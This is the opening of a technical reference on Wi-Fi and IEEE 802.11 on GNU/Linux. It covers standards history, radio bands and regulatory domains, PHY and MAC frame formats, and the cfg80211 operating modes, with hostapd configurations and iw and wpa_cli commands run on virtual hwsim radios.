---
title: "Wi-Fi and IEEE 802.11 on GNU/Linux"
subtitle: "A technical reference: radio and PHY, the 802.11 MAC, frame formats, security from WEP to WPA3, the Linux cfg80211/mac80211/nl80211 stack and drivers, wpa_supplicant/iwd/hostapd, tools, monitor mode and injection, attacks and intrusion detection, and programming in C, C++23, Rust, Go, Node.js and Python 3"
author: "Thierry GAYET"
date: "December 2026 edition (Linux 7.3, wireless-next, wpa_supplicant/hostapd 2.11 upstream — 2.10 in the Debian-trixie lab, iwd 3.x)"
lang: en-US
---

# About This Edition

This is a technical reference on **Wi-Fi (IEEE 802.11) on GNU/Linux**, written
as a companion to the Bluetooth edition in the same style: every layer from the
radio up to the application, built around the real Linux stack, with diagrams,
sequence diagrams, command lines and compilable source code in six languages.

Wi-Fi and Bluetooth share the 2.4 GHz band and a Linux heritage, but little
else: where Bluetooth is a vertically-integrated stack with its own HCI and a
single daemon (BlueZ), Wi-Fi on Linux is a layered system — `cfg80211` and
`mac80211` in the kernel, `nl80211` over netlink to user space, and a choice of
supplicant (`wpa_supplicant` or `iwd`) and access-point daemon (`hostapd`). This
document explains each of those pieces and how a frame travels through them.

Versions used throughout, as of December 2026:

| Component | Version | Notes |
|---|---|---|
| Linux kernel | 7.3 stable; `wireless-next` for driver work | cfg80211/mac80211 |
| wpa_supplicant / hostapd | 2.11 upstream; 2.10 in the reproducible lab (Debian trixie) | WPA3/SAE, OWE, 802.11ax/be support |
| iwd (iNet wireless daemon) | 3.x | Intel's lean supplicant, built-in DHCP |
| NetworkManager | 1.50+ | uses wpa_supplicant or iwd as backend |
| iw / crda-less regdb | iw 6.x, kernel-internal regdb | `crda` is obsolete since Linux 4.15 |
| Example toolchains | GCC 14+, Rust 1.85+, Go 1.22+, Node.js 18+, Python 3.10+ | see Chapter 21 |

**A note on standards names.** The IEEE publishes 802.11 amendments with letter
suffixes (802.11n, ac, ax, be); the Wi-Fi Alliance markets them as generations
(Wi-Fi 4, 5, 6, 7). Both appear throughout, mapped in Chapter 2.

**Scope and ethics.** Chapters 17–19 cover monitor mode, packet injection and
the attack/detection landscape. That material is for operating, testing and
defending networks you own or are authorized to assess. Capturing or injecting
traffic on networks you do not control is, in most jurisdictions, illegal.

All source code in Chapter 21 lives in `examples/` and is included into the
document at build time, so the listings never drift from the files. The
read-only examples (scan, station dump, regulatory query) talk to the kernel
through `nl80211`; the write examples (connect, create an AP, monitor) are shown
for reference and were reviewed rather than run end-to-end.

# 1. A Short History of Wi-Fi

**1971 — ALOHAnet.** The University of Hawai'i builds the first wireless packet
network; its random-access medium-sharing idea becomes the ancestor of CSMA/CA.

**1985 — the ISM bands opened.** The US FCC frees the 2.4 GHz (and 900 MHz,
5.8 GHz) ISM bands for unlicensed use, the regulatory precondition for Wi-Fi.

**1997 — IEEE 802.11.** The first standard: 1 and 2 Mbit/s over 2.4 GHz with
FHSS or DSSS, plus diffuse infrared. Too slow and too expensive for the mass
market, but it defined the MAC that every later amendment kept.

**1999 — 802.11b and 802.11a; the Wi-Fi Alliance.** 802.11b reaches 11 Mbit/s
on 2.4 GHz (DSSS/CCK) and becomes the first popular Wi-Fi; 802.11a reaches
54 Mbit/s on 5 GHz with OFDM. WECA (later the *Wi-Fi Alliance*) is founded to
certify interoperability and coins the name "Wi-Fi".

**2003 — 802.11g.** OFDM at 54 Mbit/s on 2.4 GHz, backward compatible with
802.11b. Wi-Fi goes mainstream in homes.

**2009 — 802.11n (Wi-Fi 4).** MIMO (multiple antennas and spatial streams),
40 MHz channels, frame aggregation and block acknowledgements. Up to
600 Mbit/s; dual-band (2.4 and 5 GHz).

**2013 — 802.11ac (Wi-Fi 5).** 5 GHz only, wider channels (80 and 160 MHz),
256-QAM, up to 8 spatial streams and downlink MU-MIMO. Gigabit Wi-Fi.

**2019–2021 — 802.11ax (Wi-Fi 6 / 6E).** OFDMA, uplink and downlink MU-MIMO,
1024-QAM, BSS coloring and Target Wake Time for dense and battery-powered
networks. **Wi-Fi 6E** (2020–21) extends it into the new **6 GHz** band.

**2024 — 802.11be (Wi-Fi 7).** 320 MHz channels (6 GHz), 4096-QAM, 16 spatial
streams, and **Multi-Link Operation (MLO)** — a station using several bands at
once. Multi-gigabit, low-latency.

**On the horizon — 802.11bn (Wi-Fi 8).** "Ultra High Reliability": not peak
speed but consistent latency, seamless roaming and coordinated multi-AP
operation. In draft as of this edition.

Security evolved in parallel and matters more than raw speed for most of this
book: **WEP** (1997, broken), **WPA/TKIP** (2003, interim), **WPA2/CCMP**
(2004, 802.11i), and **WPA3/SAE** (2018) with the KRACK- and dictionary-attack
fixes. Chapter 9 covers all of them.

![Figure 1.1: the 802.11 amendments and their Wi-Fi Alliance generation names](diagrams/ch01-timeline.svg)

# 2. Standards, Generations and the Wi-Fi Alliance

## 2.1 The amendment-to-generation map

| IEEE amendment | Year | Band(s) | Max PHY rate | Wi-Fi Alliance name |
|---|---|---|---|---|
| 802.11 | 1997 | 2.4 GHz | 2 Mbit/s | (legacy) |
| 802.11b | 1999 | 2.4 GHz | 11 Mbit/s | Wi-Fi 1 (retronym) |
| 802.11a | 1999 | 5 GHz | 54 Mbit/s | Wi-Fi 2 (retronym) |
| 802.11g | 2003 | 2.4 GHz | 54 Mbit/s | Wi-Fi 3 (retronym) |
| 802.11n | 2009 | 2.4/5 GHz | 600 Mbit/s | **Wi-Fi 4** |
| 802.11ac | 2013 | 5 GHz | ~6.9 Gbit/s | **Wi-Fi 5** |
| 802.11ax | 2019 | 2.4/5 GHz | ~9.6 Gbit/s | **Wi-Fi 6** |
| 802.11ax (6 GHz) | 2021 | +6 GHz | ~9.6 Gbit/s | **Wi-Fi 6E** |
| 802.11be | 2024 | 2.4/5/6 GHz | ~46 Gbit/s | **Wi-Fi 7** |
| 802.11bn | ~2028 | 2.4/5/6 GHz | (reliability) | **Wi-Fi 8** |

## 2.2 The supporting amendments

Many 802.11 letters are not generations but features the generations rely on:

| Amendment | Adds |
|---|---|
| 802.11d | regulatory-domain information (country element) |
| 802.11e | QoS / EDCA (voice, video access categories) |
| 802.11h | DFS and TPC (5 GHz radar coexistence) |
| 802.11i | the RSN security framework (WPA2) |
| 802.11k | radio resource measurement (neighbor reports for roaming) |
| 802.11r | fast BSS transition (fast roaming) |
| 802.11s | mesh networking |
| 802.11u | interworking / Hotspot 2.0 / Passpoint |
| 802.11v | BSS transition management (steering) |
| 802.11w | protected management frames (PMF) |
| 802.11ai | fast initial link setup (FILS) |
| 802.11az | next-generation positioning (ranging) |

::: note
When Linux tools and `iw` report capabilities you will see both worlds: the
driver advertises `HT` (802.11n), `VHT` (ac), `HE` (ax) and `EHT` (be)
capability sets, while the amendments d/k/r/v/w show up as feature flags and
information elements. Chapters 8 and 10 show where each appears.
:::

# 3. The Radio: Bands, Channels and Regulation

![Figure 3.1: the three Wi-Fi bands and their channel counts](diagrams/ill-bands.svg)

## 3.1 The three bands

- **2.4 GHz (2400–2483.5 MHz).** Shared with Bluetooth, microwave ovens and
  much else. Thirteen or fourteen 5 MHz-spaced channels, but each 802.11
  channel is ~20 MHz wide, so only **1, 6 and 11** do not overlap. Long range,
  heavy congestion.
- **5 GHz (≈5150–5895 MHz, U-NII-1..4).** Many more channels and room for
  40/80/160 MHz, but shorter range and, on large parts of the band, **DFS**
  (dynamic frequency selection) to protect radar.
- **6 GHz (5925–7125 MHz, U-NII-5..8).** Opened 2020–21 for Wi-Fi 6E/7. Nearly
  1200 MHz of clean spectrum — fifty-nine 20 MHz channels, or room for several
  320 MHz channels. Requires WPA3/OWE and power control (LPI indoors, or AFC —
  automated frequency coordination — for standard-power outdoor use).

![Figure 3.2: 2.4 GHz channels 1-14 and why only 1, 6, 11 are non-overlapping](diagrams/ill-channels24.svg)

## 3.2 Channel width and bonding

802.11n and later *bond* adjacent 20 MHz channels into wider ones for higher
throughput:

![Figure 3.3: 20/40/80/160/320 MHz channel bonding](diagrams/ill-widths.svg)

| Width | Introduced | Where it fits |
|---|---|---|
| 20 MHz | all | mandatory base; the only safe width on 2.4 GHz |
| 40 MHz | Wi-Fi 4 | 5 GHz comfortably; 2.4 GHz only in isolation |
| 80 MHz | Wi-Fi 5 | 5 GHz |
| 160 MHz | Wi-Fi 5/6 | 5 GHz (often split 80+80) and 6 GHz |
| 320 MHz | Wi-Fi 7 | 6 GHz only (needs the clean spectrum) |

Wider channels raise the peak rate but need clean air and reduce the number of
non-overlapping channels, so in dense deployments narrower channels often give
better aggregate throughput.

## 3.3 DFS and radar coexistence

On the DFS portions of 5 GHz a station or AP must listen for radar before and
during use (802.11h). On Linux the regulatory database marks these channels; an
AP started there performs a **CAC** (channel availability check) before beaconing
and must vacate on a radar hit. `iw list` shows `DFS` and `radar detection` per
channel; `iw reg get` shows the current domain's rules.

## 3.4 Regulatory domains on Linux

Allowed channels, widths and power differ by country. Linux enforces this with
a **regulatory framework**:

- The kernel ships an internal **regulatory database** (`regdb`, signed);
  the old user-space `crda` daemon is obsolete since Linux 4.15.
- The domain is set by the driver (from the card's EEPROM or the AP's country
  element, 802.11d), by the distribution (`iw reg set FR`), or by
  `CONFIG_CFG80211_DEFAULT_PS`/`cfg80211.ieee80211_regdom=` and
  `/etc/conf.d/wireless-regdom`.
- Query and set: `iw reg get`, `iw reg set DE`. A self-managed device (many
  Intel and MediaTek cards) applies its own per-interface regulatory rules.

::: warning
Setting a permissive regulatory domain to "unlock" channels or power is both a
legal problem and often ineffective — the card firmware enforces its own world
regulatory limits. Use the correct country; it is also the setting that makes
DFS and 6 GHz behave.
:::

# 4. The PHY Layer

## 4.1 From DSSS to OFDM to OFDMA

| Technique | Standards | Idea |
|---|---|---|
| **DSSS/CCK** | 802.11, b | spread each bit over a chip sequence; robust, slow |
| **OFDM** | a/g/n/ac | many narrow orthogonal subcarriers in parallel; the basis of all modern rates |
| **OFDMA** | ax/be | subdivide the OFDM subcarriers into *Resource Units* so several stations share one channel at once |

![Figure 4.1: Wi-Fi 6 OFDMA splits one channel into Resource Units for several stations](diagrams/ill-ofdma.svg)

OFDMA is the defining Wi-Fi 6 feature: instead of one station owning the whole
channel per transmission, the AP schedules many stations into resource units
within the same symbol, cutting latency and overhead in dense networks.

## 4.2 Modulation and coding (MCS)

A **Modulation and Coding Scheme** index selects a modulation (BPSK, QPSK,
16/64/256/1024/4096-QAM) and a coding rate. Higher MCS needs a cleaner signal
(higher SNR):

| Modulation | Bits/symbol | First standard | Needs |
|---|---|---|---|
| BPSK | 1 | a/g | low SNR, long range |
| QPSK | 2 | a/g | — |
| 16-QAM | 4 | a/g | — |
| 64-QAM | 6 | a/g | — |
| 256-QAM | 8 | ac (Wi-Fi 5) | good SNR |
| 1024-QAM | 10 | ax (Wi-Fi 6) | very good SNR |
| 4096-QAM | 12 | be (Wi-Fi 7) | excellent SNR, short range |

The driver reports the negotiated MCS, number of spatial streams (NSS), channel
width and guard interval per link; `iw dev wlan0 station dump` shows `tx bitrate`
with those parameters.

## 4.3 MIMO and spatial streams

Multiple antennas carry independent **spatial streams** at the same time and
frequency, multiplying throughput:

![Figure 4.2: SU-MIMO serves one client; MU-MIMO serves several at once](diagrams/ill-mimo.svg)

- **SU-MIMO** — several streams to one client.
- **MU-MIMO** — streams to several clients simultaneously (downlink in Wi-Fi 5,
  up- and downlink in Wi-Fi 6), using **beamforming** to separate them spatially.
- A radio's capability is written **Rx×Tx:streams**, e.g. `3x3:3`.

## 4.4 The PPDU: preamble formats

Every generation prepends new training and signaling fields to the physical
frame (the PPDU), while keeping the legacy preamble so older stations can detect
the transmission and defer:

![Figure 4.3: PPDU preamble formats from legacy to EHT (Wi-Fi 7)](diagrams/ill-ppdu.svg)

The legacy `L-SIG` lets any station learn the duration and back off; the
generation-specific fields (`HT-SIG`, `VHT-SIG`, `HE-SIG`, `U-SIG`/`EHT-SIG`)
carry MCS, bandwidth, MU/OFDMA allocation and, in Wi-Fi 7, multi-link info.
This is captured in the **radiotap** header when you sniff in monitor mode
(Chapter 17).

# 5. The 802.11 MAC

## 5.1 Three frame classes

![Figure 5.1: the three 802.11 frame types and their main subtypes](diagrams/ch05-frame-types.svg)

Every 802.11 frame is one of three **types**, each with **subtypes**:

| Type | Purpose | Key subtypes |
|---|---|---|
| **Management** (00) | build and maintain the link | Beacon, Probe Request/Response, Authentication, Association Request/Response, Reassociation, Disassociation, Deauthentication, Action |
| **Control** (01) | arbitrate medium access | RTS, CTS, ACK, Block Ack / Block Ack Request, PS-Poll, Trigger (HE) |
| **Data** (10) | carry payload | Data, QoS Data, Null (keep-alive/power-save) |

Management frames are the ones a sniffer sees in the clear even on a protected
network (until PMF protects some of them, §9.6), which is why so many attacks
and so much of the detection in Chapter 18 live here.

## 5.2 The MAC frame format

![Figure 5.2: the general 802.11 MAC frame and its four address fields](diagrams/ch05-mac-frame.svg)

```text
+--------+----------+------+------+------+---------+------+---------+-----------+-----+
|Frame   | Duration | Addr | Addr | Addr | Seq     | Addr | QoS Ctl | Frame     | FCS |
|Control | / ID     |  1   |  2   |  3   | Control |  4   |(opt)    | Body      |     |
| 2      |    2     |  6   |  6   |  6   |   2     |  6   |  2      | 0..n      | 4   |  bytes
+--------+----------+------+------+------+---------+------+---------+-----------+-----+
```

- **Frame Control** carries protocol version, type/subtype, and the
  `ToDS`/`FromDS`, `Retry`, `Power Mgmt`, `More Data`, `Protected` and `Order`
  flags.
- **Four addresses.** Which of RA/TA/DA/SA/BSSID each address field holds
  depends on `ToDS`/`FromDS`. The fourth address appears only in WDS/mesh (both
  DS bits set):

| ToDS | FromDS | Addr1 | Addr2 | Addr3 | Addr4 | Case |
|---|---|---|---|---|---|---|
| 0 | 0 | DA | SA | BSSID | — | IBSS / management |
| 0 | 1 | DA | BSSID | SA | — | from AP to station |
| 1 | 0 | BSSID | SA | DA | — | from station to AP |
| 1 | 1 | RA | TA | DA | SA | WDS / mesh bridge |

- **Sequence Control** carries the sequence and fragment numbers (and is the
  basis of the duplicate-detection a deauth-spoofing IDS can watch).
- **QoS Control** (QoS Data frames) carries the traffic identifier and A-MSDU bit.

## 5.3 Medium access: CSMA/CA, DCF and EDCA

Wi-Fi is half-duplex and cannot detect collisions on the air, so it *avoids*
them (CSMA/CA) rather than detecting them:

1. **Carrier sense** — physical (energy on the channel) and virtual (the **NAV**,
   set from the Duration field of overheard frames).
2. **DIFS + random backoff** — wait a distributed inter-frame space, then a
   random number of slots, before transmitting; the backoff counter freezes
   while the medium is busy.
3. **ACK** — the receiver returns an ACK after a short **SIFS**; no ACK means
   retransmit.
4. **RTS/CTS** (optional) — reserve the medium for large frames and solve the
   hidden-node problem.

**EDCA** (802.11e) adds four **access categories** — voice, video, best-effort,
background — each with its own backoff parameters, so latency-sensitive traffic
wins the medium more often.

## 5.4 Efficiency: aggregation and block ack

- **A-MSDU / A-MPDU** — pack many frames into one transmission to amortize the
  preamble and backoff overhead (802.11n+).
- **Block Ack** — acknowledge a burst of frames with a single bitmap instead of
  one ACK each.
- **TWT (Target Wake Time, Wi-Fi 6)** — the AP and station schedule wake
  windows so battery devices sleep longer.
- **BSS coloring (Wi-Fi 6)** — tag frames with a BSS "color" so a station can
  tell its own network's traffic from an overlapping one and reuse the channel
  more aggressively.


# 6. Topologies and Operating Modes

Wi-Fi is not one network shape. The same radio can be a client on someone's
access point, *be* the access point, talk straight to another laptop with no AP
at all, join a self-healing mesh, listen silently to every frame on a channel,
or shout safety messages from a moving car. Each of these is an **operating
mode** — in 802.11 terms a role the MAC plays, and on Linux a **cfg80211
interface type** (an `NL80211_IFTYPE_*` value) that a *virtual interface* (vif)
is created in. This chapter is a catalogue: for each mode, what it is, the
nl80211 iftype behind it, how to bring it up on Linux and with which daemon,
what it is good for, and how to verify it is really running.

![Figure 6.1: infrastructure BSS/ESS, ad-hoc IBSS, mesh and Wi-Fi Direct](diagrams/ch06-topologies.svg)

Two ideas run through the whole chapter:

- **A phy is not an interface.** A physical radio (`phy0`) can host several
  virtual interfaces at once, each in its own mode, *if* the driver allows that
  combination. The kernel's view of interfaces and types is `iw dev`; the
  radio's list of *which* modes and combinations it supports is `iw phy phy0
  info` (`iw list`). The stack internals that make this work — cfg80211,
  mac80211, the `wdev`/`netdev` split — are Section 10.4; here we stay at the
  "how do I run it" level.
- **The iftype drives everything.** Scanning, keys, which management frames the
  MAC will send, and which daemon can attach all depend on the interface type.
  Changing mode is usually "bring the interface down, set the type, bring it up"
  (`iw dev wlan0 set type ...`), or "add a second vif of the new type".

## 6.1 The operating-mode catalogue

Every mode below maps to exactly one `NL80211_IFTYPE_*` constant from
`include/uapi/linux/nl80211.h` (`enum nl80211_iftype`). The table is the map;
the sections expand each row.

| Mode | nl80211 iftype | 802.11 role | Driven by | Typical use | Status |
|---|---|---|---|---|---|
| **Managed / station** | `STATION` | non-AP STA in a BSS | wpa_supplicant / iwd / NM | join an AP (the common case) | current |
| **Access Point** | `AP` | AP / authenticator | hostapd (or iwd/NM SoftAP) | run a network | current |
| **AP VLAN** | `AP_VLAN` | per-station/VLAN data path | hostapd | dynamic VLANs, 4addr WDS peers | current |
| **Ad-hoc / IBSS** | `ADHOC` | peer in an independent BSS | `iw` (+ wpa_supplicant for RSN) | AP-less peer net | legacy |
| **Wi-Fi Direct GO** | `P2P_GO` | soft-AP of a P2P group | wpa_supplicant `p2p_*` | Miracast, printing, sharing | current |
| **Wi-Fi Direct client** | `P2P_CLIENT` | client of a P2P group | wpa_supplicant `p2p_*` | the other end of a P2P group | current |
| **P2P device** | `P2P_DEVICE` | P2P control/discovery entity | wpa_supplicant | discovery, GO negotiation | current |
| **Mesh point** | `MESH_POINT` | 802.11s mesh STA | `iw` (+ wpa_supplicant SAE) | multi-hop self-forming net | current |
| **Monitor** | `MONITOR` | passive receiver | `iw` + capture tools | sniffing, injection (Ch.17) | current |
| **WDS / 4-address** | 4addr on `AP`/`STA` (hist. `WDS`) | transparent L2 bridge link | hostapd + `iw set 4addr` | wireless bridge/repeater | current |
| **OCB** | `OCB` | 802.11p/V2X node | `iw` | ITS-G5 / vehicular | niche |
| **NAN / Wi-Fi Aware** | `NAN` (+ `NAN_DATA`) | neighbour-aware service disc. | (cfg80211; no std CLI) | proximity service discovery | limited |

Two more enum values exist but are not modes you configure: `UNSPECIFIED` (the
driver picks) and `PD` ("PD device", a non-netdev type added recently — not
exposed through `iw` and not documented in the UAPI header beyond its name;
its meaning is **unverified** here). The historical `NL80211_IFTYPE_WDS` type
still exists in the enum but is deprecated in favour of 4-address mode on a
normal AP/STA vif (Section 6.7).

TDLS (Section 6.8) is the odd one out: it is a *direct link within an
infrastructure BSS*, not a separate interface type — the vif stays `STATION`.

The master decision guide ("I want to … → use this mode") is Section 6.12.

### How a radio advertises its modes

Never assume a mode is available — ask the driver. `iw phy phy0 info` lists the
supported iftypes and the legal combinations:

```
$ iw phy phy0 info | grep -A 11 "Supported interface modes"
  Supported interface modes:
     * IBSS
     * managed
     * AP
     * AP/VLAN
     * monitor
     * mesh point
     * P2P-client
     * P2P-GO
     * P2P-device
     * outside context of a BSS

$ iw phy phy0 info | grep -A2 "valid interface combinations"
  valid interface combinations:
     * #{ IBSS } <= 1,                                      # (line wrapped)
       #{ managed, AP, mesh point, P2P-client, P2P-GO } <= 2048,
       #{ P2P-device } <= 1, total <= 2050, #channels <= 1

$ iw phy phy0 info | grep -A2 "software interface modes"
  software interface modes (can always be added):
     * AP/VLAN
     * monitor
```

On `mac80211_hwsim` (the virtual radios used for every demo in this chapter) the
list is generous — it is a software driver. A real card is narrower: a cheap
USB FullMAC dongle may offer only `managed` and `AP`, with monitor and mesh
absent (Section 10.2 on SoftMAC vs FullMAC). The "valid interface combinations"
block is what makes AP+STA or monitor-while-connected possible (Section 6.11).

> All command output in this chapter was produced on `mac80211_hwsim` virtual
> radios inside the throw-away lab VM (never on host Wi-Fi). hwsim faithfully
> reproduces scanning, auth/assoc, the WPA2/WPA3 handshakes, mesh and monitor
> mode, but **signal, bitrate and MCS fields are synthetic** (fixed values) —
> note that where they appear. Captured output below is lightly edited for the
> page: indentation trimmed, a long line or two wrapped, and the repetitive
> `multicast TXQ` statistics block removed.

## 6.2 Infrastructure BSS: station and access point

The infrastructure **Basic Service Set** is the ubiquitous shape: one access
point, N stations, all traffic through the AP. Several APs sharing one SSID and
a distribution system form an **Extended Service Set (ESS)** that a station
roams across (Section 7.1). Two iftypes implement it: `STATION` on the client,
`AP` on the access point.

### 6.2.1 Managed / station (STA)

`NL80211_IFTYPE_STATION` is the default type of almost every `wlanN` interface.
The station scans, authenticates and associates to one AP (Chapter 7 owns that
sequence), then a supplicant runs the 4-way handshake (§9.5). You rarely set
this type by hand — interfaces come up `managed` — you point a supplicant at it:

```sh
# wpa_supplicant (headless); config in §13
wpa_supplicant -B -i wlan0 -c /etc/wpa_supplicant/wpa_supplicant.conf
# or iwd:            iwctl station wlan0 connect MyNetwork
# or NetworkManager: nmcli dev wifi connect MyNetwork password '...'
```

Verify the type, the live link and the AP you are bound to:

```
$ iw dev wlan1 info
Interface wlan1
	addr 02:00:00:00:01:00
	ssid lab-infra
	type managed
	channel 6 (2437 MHz), width: 20 MHz
$ iw dev wlan1 link
Connected to 02:00:00:00:00:00 (on wlan1)
	SSID: lab-infra
	freq: 2437.0
	signal: -30 dBm                 # synthetic (hwsim)
	rx bitrate: 1.0 MBit/s
	tx bitrate: 13.0 MBit/s MCS 8   # synthetic
	dtim period: 2
	beacon int: 100
$ iw dev wlan1 station dump         # the AP, as seen by the STA
Station 02:00:00:00:00:00 (on wlan1)
	signal:  	-30 dBm
	authorized:	yes
	authenticated:	yes
	associated:	yes
	WMM/WME:	yes
	TDLS peer:	no
```

The `station dump` from the client shows the **one** peer a managed STA has: its
AP. BSS selection among candidates for the same SSID, and roaming between them,
are Section 7.1. (Signal and bitrate above are hwsim's synthetic values.)

### 6.2.2 Access Point (AP) with hostapd

`NL80211_IFTYPE_AP` turns the radio into an access point: it beacons, answers
probes, and acts as the 802.1X/SAE **authenticator**. On Linux the AP daemon is
**hostapd** (iwd and NetworkManager can also bring up a SoftAP — Section 6.2.4).
Deep hostapd configuration is Chapter 13 and security per mode is Chapter 9;
here are three minimal, complete `hostapd.conf` files.

**Open (no security) — captive portals, guest, test only:**

```ini
interface=wlan0
driver=nl80211
ssid=lab-open
hw_mode=g            # 'g' = 2.4 GHz; 'a' = 5/6 GHz
channel=6
ieee80211n=1
```

**WPA2-Personal (CCMP):**

```ini
interface=wlan0
driver=nl80211
ssid=lab-wpa2
hw_mode=a
channel=36
ieee80211n=1
ieee80211ac=1
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=correct horse battery staple
```

**WPA3-Personal (SAE), PMF required:**

```ini
interface=wlan0
driver=nl80211
ssid=lab-wpa3
hw_mode=a
channel=36
ieee80211n=1
ieee80211ac=1
wpa=2                # RSN; the AKM below is what selects WPA3
wpa_key_mgmt=SAE
rsn_pairwise=CCMP
ieee80211w=2         # management-frame protection: 2 = required (SAE needs it)
sae_pwe=2            # hash-to-element (H2E); see §9.6
sae_password=correct horse battery staple
```

Start it and verify it reached the `ENABLED` state, then watch clients attach:

```sh
hostapd -B /etc/hostapd/hostapd.conf        # -B = background
hostapd_cli -i wlan0 status                 # look for state=ENABLED
```

```
$ iw dev wlan0 info
Interface wlan0
	ssid lab-infra
	type AP
	channel 6 (2437 MHz), width: 20 MHz
$ iw dev wlan0 station dump         # the client, as seen by the AP
Station 02:00:00:00:01:00 (on wlan0)
	rx bitrate:	13.0 MBit/s MCS 8
	authorized:	yes
	authenticated:	yes
	associated:	yes
	WMM/WME:	yes
	MFP:		no
```

On the AP, each associated client is a row in `station dump`; `iw dev wlan0
info` shows `type AP`. Use a mixed `wpa_key_mgmt=WPA-PSK SAE` to accept both
WPA2 and WPA3 clients (a "transition mode"; see §9.6 for its trade-offs).

### 6.2.3 AP_VLAN: per-station VLANs

`NL80211_IFTYPE_AP_VLAN` is a data-path child of an `AP` vif. hostapd creates
these automatically; you do not set the type by hand. Two uses:

- **Dynamic VLANs.** With `dynamic_vlan=1` and a RADIUS server returning
  `Tunnel-Private-Group-ID`, hostapd puts each authenticated station onto a
  VLAN by moving its traffic to an `AP_VLAN` interface (e.g. `wlan0.100`)
  bridged to the matching tagged bridge. One SSID, many isolated VLANs
  (enterprise, §9.2).
- **4-address WDS peers.** With `wds_sta=1`, each 4addr client gets its own
  `AP_VLAN`-style `wds` interface on the AP side (Section 6.7).

```ini
# add to a WPA2/WPA3-Enterprise hostapd.conf (EAP/RADIUS set up in Ch.9/13)
dynamic_vlan=1
vlan_file=/etc/hostapd/hostapd.vlan      # maps VLAN IDs to interface names
vlan_tagged_interface=eth0               # trunk the AP_VLANs ride out on
```

Verify with `iw dev` (the `wlan0.N` / `wds` vifs appear as `type AP_VLAN`) and
`bridge link`.

### 6.2.4 SoftAP, hotspot and tethering

"SoftAP" just means an `AP` vif on an ordinary client card rather than on a
dedicated access point. The card must list `AP` in its supported modes and a
combination that allows it (often "1 managed + 1 AP", Section 6.11). Three
higher-level front ends drive hostapd-equivalent behaviour for you:

```sh
# NetworkManager: one command creates a WPA2 hotspot sharing the uplink
nmcli dev wifi hotspot ifname wlan0 ssid MyHotspot password 'sharedsecret'
nmcli dev wifi show-password          # show the generated QR/PSK

# iwd: switch the device to AP mode and start a named AP
iwctl device wlan0 set-mode ap
iwctl ap wlan0 start MyHotspot sharedsecret
#   AP profiles live in /var/lib/iwd/ap/<name>.ap

# create_ap (a scripted hostapd+dnsmasq NAT hotspot), if installed
create_ap wlan0 eth0 MyHotspot sharedsecret
```

NetworkManager and `create_ap` set up NAT and a DHCP server (dnsmasq) so the
hotspot shares an upstream link; iwd's AP mode provides DHCP but you arrange
routing. All three ultimately create an `NL80211_IFTYPE_AP` vif — verify with
`iw dev wlan0 info` showing `type AP`.

## 6.3 Ad-hoc / IBSS

An **Independent BSS** (`NL80211_IFTYPE_ADHOC`) has no access point: stations
that share a cell (same SSID/BSSID and channel) exchange data directly, peer to
peer. It is the oldest 802.11 topology and the simplest to stand up with just
`iw`, but it is effectively **legacy**: it has no modern security story
(RSN-IBSS exists but is awkward and rarely used), no power-save for the
"owner", poor interop, and no HT/VHT/HE rates in practice. For AP-less links,
Wi-Fi Direct (Section 6.4) or mesh (Section 6.5) have superseded it.

Bring two stations into the same IBSS:

```sh
ip link set wlan0 down
iw dev wlan0 set type ibss
ip link set wlan0 up
iw dev wlan0 ibss join lab-ibss 2412 HT20     # SSID, freq (MHz), width
# repeat on the second station with the same SSID/freq
```

```
$ iw dev wlan0 set type ibss
$ iw dev wlan0 ibss join lab-ibss 2412 HT20
$ iw dev wlan0 info
Interface wlan0
	ssid lab-ibss
	type IBSS
	channel 1 (2412 MHz), width: 20 MHz
$ iw dev wlan0 link
Joined IBSS 72:3b:aa:5f:3f:7a (on wlan0)      # the generated IBSS BSSID
	SSID: lab-ibss
	freq: 2412.0
$ iw dev wlan0 station dump
                                              # (empty in this run)
```

`iw dev wlan0 info` shows `type IBSS` and `link` shows the cell's randomly
generated BSSID. In this short hwsim run the peer had not yet shown up in
`station dump` (IBSS beacon-driven merging is slower than an AP association);
once the two stations hear each other, each peer appears there. For an
encrypted IBSS, wpa_supplicant with `mode=1` and `key_mgmt=WPA-PSK` (RSN-IBSS)
drives the keys instead of `iw`.
Leave with `iw dev wlan0 ibss leave`.

## 6.4 Wi-Fi Direct (P2P)

**Wi-Fi Direct** (Wi-Fi Alliance "Wi-Fi P2P") is the "direct" connection most
users mean: two devices form a group with no infrastructure AP, but using the
full modern security and discovery machinery. One device becomes the **Group
Owner (GO)** — essentially a soft-AP for the group — and the others are **P2P
Clients**. It is what Miracast/wireless display, Android "Wi-Fi Direct" file
transfer, and many wireless printers and cameras use.

Three iftypes are involved:

- `NL80211_IFTYPE_P2P_DEVICE` — a non-netdev control entity (no `wlanN` in `ip
  link`; it has a `wdev` id, created via `NL80211_CMD_START_P2P_DEVICE`). It
  does discovery and GO negotiation.
- `NL80211_IFTYPE_P2P_GO` — the group owner's data vif (a soft-AP).
- `NL80211_IFTYPE_P2P_CLIENT` — a client's data vif in the group.

The driver is **wpa_supplicant** via the `p2p_*` commands (`wpa_cli`). The flow:

```sh
# wpa_supplicant must be running with P2P enabled on the interface
wpa_cli -i wlan0 p2p_find                 # discovery (Probe/GO-neg frames)
wpa_cli -i wlan0 p2p_peers                # list discovered peer device addrs
# connect with push-button provisioning (WPS PBC); pin also possible:
wpa_cli -i wlan0 p2p_connect <peer> pbc go_intent=7
#   go_intent 0..15 biases who becomes GO; higher = more likely GO
# or create a standalone autonomous group (this device is GO):
wpa_cli -i wlan0 p2p_group_add
```

**GO negotiation** decides who is GO from the two `go_intent` values, then
**provisioning** runs (WPS push-button `pbc`, or `pin`), then the client
associates to the GO exactly like to any WPA2 AP. A **persistent group**
(`p2p_connect ... persistent`, or `p2p_group_add persistent`) stores the
credentials so the same pair re-forms without re-provisioning — this is how
"remembered" Miracast sinks reconnect.

On the lab's virtual radios, discovery works; GO negotiation may or may not
complete depending on hwsim timing, so the demo shows discovery and labels the
rest honestly:

```
$ iw dev | grep -A2 -i p2p            # the non-netdev P2P-Device
		type P2P-device
	Interface wlan1
$ wpa_cli -i wlan0 p2p_find
OK
$ wpa_cli -i wlan0 p2p_peers
42:00:00:00:01:00                     # the other radio's P2P device address
$ wpa_cli -i wlan1 p2p_peers
42:00:00:00:00:00
$ wpa_cli -i wlan1 p2p_connect 42:00:00:00:01:00 pbc go_intent=1
FAIL                                  # GO negotiation not completed on hwsim
$ iw dev                              # the P2P-device vifs (no group formed)
  ... Unnamed/non-netdev interface, type P2P-device, addr 42:00:00:00:00:00
  ... Unnamed/non-netdev interface, type P2P-device, addr 42:00:00:00:01:00
```

